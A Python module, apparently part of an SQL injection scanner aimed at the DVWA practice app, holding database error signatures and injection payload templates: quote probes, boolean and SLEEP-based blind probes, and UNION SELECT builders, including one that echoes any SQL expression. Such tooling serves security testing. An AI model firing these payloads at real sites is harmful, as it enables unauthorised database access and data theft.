"""注入 payload 模板与 SQL 错误特征。

模板里的 ``{v}`` 会被替换为目标参数的原始值，``{sleep}`` 会被替换为
时间盲注的秒数。默认针对 MySQL / MariaDB（DVWA 使用 MySQL）。
"""

from __future__ import annotations

# --------------------------------------------------------------------------
# 各数据库的报错特征。命中任意一条即可认为 payload 进入了 SQL 解析器。
# 顺序有讲究：先匹配到的数据库类型会作为报告里的标签。
# --------------------------------------------------------------------------
ERROR_PATTERNS: tuple[tuple[str, tuple[bytes, ...]], ...] = (
    (
        "MySQL",
        (
            b"You have an error in your SQL syntax",
            b"check the manual that corresponds to your MySQL",
            b"check the manual that corresponds to your MariaDB",
            b"mysqli_sql_exception",
            b"Warning: mysqli",
            b"SQLSTATE[42000]",
            b"different number of columns",
        ),
    ),
    (
        "MSSQL",
        (
            b"Unclosed quotation mark after the character string",
            b"Incorrect syntax near",
            b"Microsoft OLE DB Provider for SQL Server",
            b"System.Data.SqlClient.SqlException",
            b"SqlException",
        ),
    ),
    (
        "PostgreSQL",
        (
            b"PostgreSQL",
            b"pg_query()",
            b"syntax error at or near",
            b"unterminated quoted string",
        ),
    ),
    (
        "Oracle",
        (
            b"ORA-0",
            b"quoted string not properly terminated",
        ),
    ),
    (
        "SQLite",
        (
            b"SQLite/JDBCDriver",
            b"SQLITE_ERROR",
            b"unrecognized token:",
        ),
    ),
)

# 错误回显探测：在参数后添加一个非法字符
ERROR_PROBES: tuple[tuple[str, str], ...] = (
    ("单引号", "{v}'"),
    ("双引号", '{v}"'),
)

# 布尔盲注探测：(名称, 恒真 payload, 恒假 payload)
BOOLEAN_PROBES: tuple[tuple[str, str, str], ...] = (
    ("字符串闭合", "{v}' AND '1'='1", "{v}' AND '1'='2"),
    ("数字闭合", "{v} AND 1=1", "{v} AND 1=2"),
)

# 时间盲注探测：(名称, 含 {sleep} 的 payload)
TIME_PROBES: tuple[tuple[str, str], ...] = (
    ("MySQL 字符串闭合", "{v}' AND SLEEP({sleep})-- -"),
    ("MySQL 数字闭合", "{v} AND SLEEP({sleep})-- -"),
    ("PostgreSQL", "{v}' AND 1=(SELECT 1 FROM PG_SLEEP({sleep}))-- -"),
)

# UNION 探测最多尝试的列数
MAX_UNION_COLUMNS = 8

# UNION 回显标记。标记不直接出现在 payload 中，而是用 CHAR() 在数据库里拼出来，
# 这样即使页面原样回显 payload，也不会误把 payload 里的标记当成 SQL 回显。
UNION_MARKER = "SQLISCAN_A"


def sql_char_expr(text: str) -> str:
    """把字符串转成 MySQL 的 CHAR(83,81,...) 表达式。"""
    return "CHAR(" + ",".join(str(ord(ch)) for ch in text) + ")"


def union_column_payload(value: str, columns: int) -> str:
    """用于探测列数的 payload：UNION SELECT NULL,NULL..."""
    cols = ",".join(["NULL"] * columns)
    return f"{value}' UNION SELECT {cols}-- -"


def union_expr_payload(value: str, columns: int, expression: str) -> str:
    """把任意 SQL 表达式放到 UNION 的第一列回显。"""
    cols = [expression] + ["NULL"] * (columns - 1)
    return f"{value}' UNION SELECT " + ",".join(cols) + "-- -"


def union_marker_payload(value: str, columns: int, marker: str = UNION_MARKER) -> str:
    """在指定列数下让数据库回显一个标记，确认 UNION 真正执行。"""
    return union_expr_payload(value, columns, sql_char_expr(marker))


def find_sql_errors(
    content: bytes, exclude: frozenset[bytes] | set[bytes] = frozenset()
) -> list[tuple[str, bytes]]:
    """返回响应中命中的 (数据库类型, 特征串)；``exclude`` 里的特征会被忽略。"""
    hits: list[tuple[str, bytes]] = []
    for db, needles in ERROR_PATTERNS:
        for needle in needles:
            if needle in exclude:
                continue
            if needle in content:
                hits.append((db, needle))
                break
    return hits
